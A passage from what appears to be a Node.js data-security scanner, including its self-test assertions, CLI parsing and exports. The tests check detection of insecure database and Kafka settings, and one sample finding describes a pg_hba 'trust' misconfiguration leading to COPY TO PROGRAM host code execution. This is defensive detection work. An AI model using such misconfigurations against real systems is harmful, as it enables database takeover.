      fs.mkdirSync(path.dirname(full), { recursive: true });
      fs.writeFileSync(full, content, 'utf8');
    }

    const vulnInv = buildInventory(vulnDir, { maxEntries: 0, maxRedFlags: 0 });
    const safeInv = buildInventory(safeDir, { maxEntries: 0, maxRedFlags: 0 });
    const safeWithTests = scanRedFlags(safeDir, { maxRedFlags: 0, includeTests: true });

    const expectedIds = RED_FLAG_RULES.map((r) => r.id);
    const hitIds = new Set(vulnInv.red_flags.map((rf) => rf.id));
    for (const id of expectedIds) {
      assert(hitIds.has(id), `triggered red flag rule ${id}`);
    }
    assert(vulnInv.detected_stacks.includes('postgresql'), 'detected postgresql stack');
    assert(vulnInv.detected_stacks.includes('mysql'), 'detected mysql stack');
    assert(vulnInv.detected_stacks.includes('redis'), 'detected redis stack');
    assert(vulnInv.detected_stacks.includes('mongodb'), 'detected mongodb stack');
    assert(vulnInv.detected_stacks.includes('search_vector'), 'detected search_vector stack');
    assert(vulnInv.detected_stacks.includes('migrations_orm'), 'detected migrations_orm stack');
    assert(vulnInv.detected_stacks.includes('warehouses_streaming'), 'detected warehouses_streaming stack');
    assert(vulnInv.detected_stacks.includes('privacy_pii'), 'detected privacy_pii stack');
    assert(vulnInv.recommended_resources.length === 6, 'recommended_resources covers all 6 data resources');
    assert(
      vulnInv.red_flags.filter((rf) => rf.id === 'kafka_allow_everyone_no_acl_or_plaintext_all').length === 7,
      'flags Kafka allow.everyone, PLAINTEXT://0.0.0.0, PLAINTEXT://:9092, YAML quoted/unquoted KAFKA_*/KAFKA_CFG_*/[::] listeners'
    );
    const kafkaOnlyDir = path.join(tmpDir, 'kafka-compose-only');
    fs.mkdirSync(kafkaOnlyDir, { recursive: true });
    fs.writeFileSync(
      path.join(kafkaOnlyDir, 'docker-compose.yml'),
      'services:\n  kafka:\n    environment:\n      - "KAFKA_LISTENERS=PLAINTEXT://0.0.0.0:9092"\n',
      'utf8'
    );
    const kafkaOnlyInv = buildInventory(kafkaOnlyDir, { maxEntries: 0, maxRedFlags: 0 });
    assert(
      kafkaOnlyInv.detected_stacks.includes('warehouses_streaming') &&
        kafkaOnlyInv.recommended_resources.includes('resources/stacks/warehouses-streaming-dlp.md') &&
        kafkaOnlyInv.entry_points.some((ep) => ep.categories.includes('nosql_cache_search_config')) &&
        kafkaOnlyInv.red_flags.some((rf) => rf.id === 'kafka_allow_everyone_no_acl_or_plaintext_all'),
      'standalone Kafka docker-compose detects warehouses_streaming stack, recommends resource, and surfaces entry point + red flag'
    );

    assert(vulnInv.paths_are_untrusted_data === true, 'inventory marks paths_are_untrusted_data');
    assert(
      vulnInv.red_flags.filter((rf) => rf.id === 'pg_security_definer_missing_search_path').length === 2,
      'flags both missing search_path and unsafe SET search_path = public'
    );
    assert(
      vulnInv.red_flags.some((rf) => rf.file === '.env.production.local' && rf.id === 'db_connection_tls_disabled'),
      'scans multi-dot .env.production.local for PGSSLMODE=disable'
    );
    assert(
      vulnInv.red_flags.filter((rf) => rf.id === 'mysql_local_infile_on').length === 2,
      'flags both numeric local_infile = 1 and quoted local_infile = "ON"'
    );
    assert(
      vulnInv.red_flags.filter((rf) => rf.id === 'db_tls_unverified_cert_or_require').length >= 3,
      'flags sslmode=require, PGSSLMODE=require, and JSON/TS TrustServerCertificate: true'
    );
    assert(
      vulnInv.red_flags.filter((rf) => rf.id === 'pg_grant_public_schema_create').length === 2,
      'flags both GRANT CREATE ON SCHEMA public TO PUBLIC and GRANT ALL PRIVILEGES ON TABLE ... TO PUBLIC'
    );
    assert(
      vulnInv.red_flags.some((rf) => rf.id === 'mongo_bind_all_interfaces' && rf.rule === 'DAT-06'),
      'flags MongoDB net.bindIp: 0.0.0.0 (DAT-06)'
    );
    assert(
      vulnInv.red_flags.filter((rf) => rf.id === 'console_log_sensitive_field').length === 2,
      'flags console.log(user.password) and interpolated logger.info(auth.accessToken) (DAT-10)'
    );
    assert(
      vulnInv.red_flags.filter((rf) => rf.id === 'orm_prod_query_logging').length >= 4,
      'flags ORM query logging across Prisma, quoted TypeORM logging: all, Spring .properties, and Hibernate .xml'
    );
    assert(safeInv.total_red_flags === 0, `hardened data fixtures yield 0 false positives (got ${safeInv.total_red_flags})`);
    assert(safeInv.red_flags_skipped_test_files === 1, 'default scan skips tests/bad_pg.sql');
    assert(safeWithTests.total_red_flags === 1, 'includeTests scans tests/bad_pg.sql');

    assert(isValidDataRule('DAT-01') && isValidDataRule('DAT-16'), 'valid DAT-01..16 accepted');
    assert(!isValidDataRule('DAT-00') && !isValidDataRule('DAT-17') && !isValidDataRule('CLD-01'), 'invalid rules rejected');

    const validFinding = validateFindings(
      {
        findings: [
          {
            id: 'D-01',
            rule: 'DAT-01',
            status: 'EXPLOITABLE',
            severity: 'CRITICAL',
            location: 'db/pg_hba.conf:1',
            falsification_checked: true,
            exploit_trace: {
              entry_point: 'PostgreSQL TCP listener exposed to 0.0.0.0/0 subnet',
              data_flow: 'Unauthenticated client connects as superuser via pg_hba.conf rule',
              failed_control: 'pg_hba.conf line 1 configures auth-method trust instead of scram-sha-256',
              impact: 'Full database read/write takeover and COPY TO PROGRAM host RCE',
            },
          },
        ],
      },
      { rootDir: vulnDir }
    );
    assert(validFinding.valid && validFinding.locations_verified, 'valid EXPLOITABLE data finding passes with --root');

    const sqlCommentFinding = validateFindings(
      {
        findings: [
          {
            id: 'D-02',
            rule: 'DAT-04',
            status: 'EXPLOITABLE',
            severity: 'HIGH',
            location: 'migrations/001_hardened.sql:1',
            falsification_checked: true,
            exploit_trace: {
              entry_point: 'Comment line in SQL migration file',
              data_flow: 'No active DDL statement on SQL comment line',
              failed_control: 'Must reject -- comment-only EXPLOITABLE finding',
              impact: 'Prevents false-positive citations pointing to SQL comments',
            },
          },
        ],
      },
      { rootDir: safeDir }
    );
    assert(!sqlCommentFinding.valid, 'rejects EXPLOITABLE finding pointing to -- SQL comment line');

    const sqlBlockCommentFinding = validateFindings(
      {
        findings: [
          {
            id: 'D-03',
            rule: 'DAT-09',
            status: 'EXPLOITABLE',
            severity: 'CRITICAL',
            location: 'migrations/001_hardened.sql:3',
            falsification_checked: true,
            exploit_trace: {
              entry_point: 'Block comment line in SQL migration file',
              data_flow: 'No active COPY statement inside SQL block comment',
              failed_control: 'Must reject /* */ block-comment EXPLOITABLE finding',
              impact: 'Prevents false-positive citations inside multi-line SQL comments',
            },
          },
        ],
      },
      { rootDir: safeDir }
    );
    assert(!sqlBlockCommentFinding.valid, 'rejects EXPLOITABLE finding pointing inside /* */ SQL block comment');

    const noRootReq = validateFindings({ findings: [] }, { requireRoot: true });
    assert(!noRootReq.valid, 'requireRoot rejects missing rootDir');

    const missingInv = buildInventory(path.join(tmpDir, 'nonexistent-dir'));
    assert(
      missingInv.coverage.complete === false &&
        missingInv.coverage.skipped_dirs.some((d) => d.path === '.' && d.reason === 'unreadable'),
      'missing target sets coverage.complete=false and records unreadable root dir'
    );

    const whDir = path.join(tmpDir, 'warehouses-streaming');
    fs.mkdirSync(whDir, { recursive: true });
    fs.writeFileSync(path.join(whDir, 'dbt_project.yml'), 'name: lakehouse\n');
    const whInv = buildInventory(whDir, { maxEntries: 0, maxRedFlags: 0 });
    assert(
      whInv.detected_stacks.includes('warehouses_streaming') &&
        whInv.recommended_resources.includes('resources/stacks/warehouses-streaming-dlp.md'),
      'recommends resources/stacks/warehouses-streaming-dlp.md on dbt/warehouse repos'
    );
    assert(
      !computeRecommendedResources(['postgresql']).includes('resources/stacks/warehouses-streaming-dlp.md'),
      'does not recommend warehouses-streaming-dlp.md on plain PostgreSQL repos'
    );

    const drizzleMtsDir = path.join(tmpDir, 'drizzle-mts');
    fs.mkdirSync(drizzleMtsDir, { recursive: true });
    fs.writeFileSync(path.join(drizzleMtsDir, 'drizzle.config.mts'), "export default { dialect: 'postgresql' };\n");
    const drizzleMtsInv = buildInventory(drizzleMtsDir, { maxEntries: 0, maxRedFlags: 0 });
    assert(
      drizzleMtsInv.detected_stacks.includes('migrations_orm') &&
        drizzleMtsInv.entry_points.some((ep) => ep.file === 'drizzle.config.mts'),
      'detects drizzle.config.mts as migrations_orm stack and entry point'
    );
  } finally {
    fs.rmSync(tmpDir, { recursive: true, force: true });
  }

  console.log(JSON.stringify({ status: 'ok', tests_passed: assertions.length }, null, 2));
}

function printUsage() {
  console.error(
    [
      'Usage:',
      '  node data-guard.cjs inventory [targetDir] [--max-entries <N>] [--max-red-flags <N>] [--max-files <N>] [--include-tests] [--fail-on-red-flags]',
      '  node data-guard.cjs validate <findings.json> --root <dir> [--allow-unverified-locations] [--require-snippet]',
      '  node data-guard.cjs self-test',
    ].join('\n')
  );
}

function main() {
  const [, , command, ...rest] = process.argv;
  if (!command || command === '--help' || command === '-h') {
    printUsage();
    process.exit(command ? 0 : 1);
  }

  if (command === 'inventory') {
    let targetDir = '.';
    let targetDirSet = false;
    let maxEntries = 200;
    let maxRedFlags = 100;
    let maxFiles = DEFAULT_MAX_FILES;
    let includeTests = false;
    let failOnRedFlags = false;
    for (let i = 0; i < rest.length; i++) {
      const arg = rest[i];
      if (arg === '--help' || arg === '-h') {
        printUsage();
        process.exit(0);
      } else if (arg === '--include-tests') {
        includeTests = true;
      } else if (arg === '--fail-on-red-flags') {
        failOnRedFlags = true;
      } else if (arg === '--max-entries') {
        const nextVal = rest[++i];
        if (nextVal === undefined || nextVal.startsWith('-')) {
          console.error('Missing value for --max-entries.');
          process.exit(1);
        }
        const parsed = Number(nextVal);
        if (!Number.isInteger(parsed) || parsed < 0) {
          console.error('Invalid --max-entries value (expected non-negative integer).');
          process.exit(1);
        }
        maxEntries = parsed;
      } else if (arg === '--max-red-flags') {
        const nextVal = rest[++i];
        if (nextVal === undefined || nextVal.startsWith('-')) {
          console.error('Missing value for --max-red-flags.');
          process.exit(1);
        }
        const parsed = Number(nextVal);
        if (!Number.isInteger(parsed) || parsed < 0) {
          console.error('Invalid --max-red-flags value (expected non-negative integer).');
          process.exit(1);
        }
        maxRedFlags = parsed;
      } else if (arg === '--max-files') {
        const nextVal = rest[++i];
        if (nextVal === undefined || nextVal.startsWith('-')) {
          console.error('Missing value for --max-files.');
          process.exit(1);
        }
        const parsed = Number(nextVal);
        if (!Number.isInteger(parsed) || parsed < 0) {
          console.error('Invalid --max-files value (expected non-negative integer).');
          process.exit(1);
        }
        maxFiles = parsed;
      } else if (arg.startsWith('-')) {
        console.error(`Unknown option for inventory: ${sanitizeOutputPath(arg)}`);
        printUsage();
        process.exit(1);
      } else if (!targetDirSet) {
        targetDir = arg;
        targetDirSet = true;
      } else {
        console.error(`Unexpected extra argument for inventory: ${sanitizeOutputPath(arg)}`);
        printUsage();
        process.exit(1);
      }
    }
    const resolvedTarget = path.resolve(targetDir || '.');
    try {
      if (!fs.statSync(resolvedTarget).isDirectory()) {
        console.error(`Invalid inventory target "${sanitizeOutputPath(targetDir)}": not a directory.`);
        process.exit(1);
      }
    } catch {
      console.error(`Invalid inventory target "${sanitizeOutputPath(targetDir)}": directory does not exist or is not accessible.`);
      process.exit(1);
    }
    const result = buildInventory(targetDir, { maxEntries, maxRedFlags, maxFiles, includeTests });
    console.log(JSON.stringify(result, null, 2));
    if (failOnRedFlags && result.total_red_flags > 0) process.exitCode = 2;
  } else if (command === 'validate') {
    let findingsPath = null;
    let rootDir = null;
    let requireRoot = true;
    let requireSnippet = false;
    for (let i = 0; i < rest.length; i++) {
      const arg = rest[i];
      if (arg === '--help' || arg === '-h') {
        printUsage();
        process.exit(0);
      } else if (arg === '--require-root') {
        requireRoot = true;
      } else if (arg === '--allow-unverified-locations') {
        requireRoot = false;
      } else if (arg === '--require-snippet') {
        requireSnippet = true;
      } else if (arg === '--root') {
        const nextVal = rest[++i];
        if (nextVal === undefined || nextVal.startsWith('-')) {
          console.error('Missing value for --root.');
          process.exit(1);
        }
        rootDir = nextVal;
      } else if (arg.startsWith('-')) {
        console.error(`Unknown option for validate: ${sanitizeOutputPath(arg)}`);
        printUsage();
        process.exit(1);
      } else if (!findingsPath) {
        findingsPath = arg;
      } else {
        console.error(`Unexpected extra argument for validate: ${sanitizeOutputPath(arg)}`);
        printUsage();
        process.exit(1);
      }
    }
    if (!findingsPath) {
      printUsage();
      process.exit(1);
    }
    const targetFile = path.resolve(findingsPath);
    let raw;
    try {
      const st = fs.statSync(targetFile);
      if (!st.isFile() || st.size > MAX_FILE_BYTES) {
        throw new Error(`Findings file must be a regular file <= ${MAX_FILE_BYTES} bytes`);
      }
      raw = JSON.parse(fs.readFileSync(targetFile, 'utf8').replace(/^\uFEFF/, ''));
    } catch (err) {
      console.error(JSON.stringify({ valid: false, errors: [`Failed to read/parse JSON: ${sanitizeOutputPath(err.message)}`] }, null, 2));
      process.exit(1);
    }
    const result = validateFindings(raw, { rootDir, requireRoot, requireSnippet });
    console.log(JSON.stringify(result, null, 2));
    if (!result.valid) process.exitCode = 1;
  } else if (command === 'self-test') {
    runSelfTest();
  } else {
    printUsage();
    process.exit(1);
  }
}

const SHARED_CONTRACT = {
  MAX_FILE_BYTES,
  MAX_LINE_LENGTH,
  DEFAULT_MAX_FILES,
  MIN_TRACE_LINK_CHARS,
  MIN_CODE_SNIPPET_CHARS,
  MAX_COVERAGE_LIST,
  QUIET_IGNORE_DIRS: [...QUIET_IGNORE_DIRS].sort(),
  BINARY_CREDENTIAL_EXTS: [...BINARY_CREDENTIAL_EXTS].sort(),
  TRACE_LINKS: [...TRACE_LINKS],
  COVERAGE_NOTE,
  UNSCANNED_LANGUAGE_EXTS,
};

module.exports = {
  buildInventory,
  scanRedFlags,
  validateFindings,
  computeRecommendedResources,
  isValidDataRule,
  isTestOrFixturePath,
  stripInlineComment,
  maskMultilineBlockComments,
  maskDiagnosticMessageStrings,
  maskDiagnosticLines,
  sanitizeOutputPath,
  selectPrioritizedRedFlags,
  checkTraceQuality,
  SHARED_CONTRACT,
  ENTRY_POINT_PATTERNS,
  RED_FLAG_RULES,
};

if (require.main === module) {
  main();
}
